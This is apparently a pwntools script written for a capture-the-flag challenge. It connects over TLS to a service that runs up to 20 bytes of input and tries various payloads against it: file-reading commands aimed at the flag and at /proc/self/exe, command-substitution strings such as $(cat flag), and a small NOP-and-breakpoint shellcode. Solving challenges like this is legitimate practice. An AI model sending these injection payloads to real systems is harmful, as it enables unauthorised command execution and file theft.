#!/usr/bin/env python3
from pwn import *
import ssl
import socket

context.log_level = 'warn'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def try_cmd(cmd):
    context_ssl = ssl.create_default_context()
    context_ssl.check_hostname = False
    context_ssl.verify_mode = ssl.CERT_NONE
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((HOST, PORT))
    
    ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
    
    welcome = ssl_sock.recv(4096)
    ssl_sock.send(cmd)
    
    all_data = b""
    try:
        while True:
            data = ssl_sock.recv(4096)
            if not data:
                break
            all_data += data
            if len(all_data) > 10000:
                break
    except:
        pass
    
    ssl_sock.close()
    
    return all_data

print("Testing special commands that might reveal information...")

# Maybe there's a way to read the binary itself or get info
special = [
    b"cat /proc/self/exe\n",    # Read own binary (19 bytes)
    b"xxd /proc/self/exe\n",    # Hex dump own binary - too long (20 bytes + newline = 21, so exactly 20 without \n works if service adds \n)
    b"file flag\n",              # File type of flag
    b"stat flag\n",              # Stat flag file
    b"wc flag\n",                # Word count
    b"md5sum flag\n",            # MD5 of flag (13 bytes)
    b"sha1sum flag\n",           # SHA1 of flag (14 bytes)
    b"base64 flag\n",            # Base64 encode flag (13 bytes)
    b"uuencode flag f\n",        # UUencode flag (17 bytes)
]

for cmd in special:
    print(f"\nTrying: {cmd[:40]}")
    result = try_cmd(cmd)
    if len(result) > 100:
        print(f"  Got {len(result)} bytes of response!")
        print(result[:500].decode('latin-1', errors='ignore'))
    elif result != b'Send up to 20 bytes (newline-terminated OK). They will be executed.\nExecuting 20 bytes now...\n':
        print(f"  Different response: {result}")

# Maybe I need to  compile/run something?
print("\n" + "="*60)
print("Maybe shellcode execution?")
print("="*60)

# Try sending raw shellcode
shellcode = b"\x90" * 10 + b"\xcc"  # NOPs + breakpoint
result = try_cmd(shellcode + b"\n")
print(f"Shellcode result: {len(result)} bytes")

# Try just getting an error that might reveal something
print("\n" + "="*60)
print("Trying to trigger errors...")
print("="*60)

errors = [
    b"$(cat flag)\n",           # Command substitution (13 bytes)
    b"`cat flag`\n",            # Backtick command sub (11 bytes)
    b"flag\n",                  # Try to execute flag as command
    b"./flag\n",                # Execute flag in current dir
    b"/flag\n",                 # Execute flag in root
    b"exec flag\n",             # Exec flag (10 bytes)
]

for cmd in errors:
    print(f"\nTrying: {cmd}")
    result = try_cmd(cmd)
    if len(result) > 100 or b"error" in result.lower() or b"cannot" in result.lower():
        print(f"  Interesting: {result}")
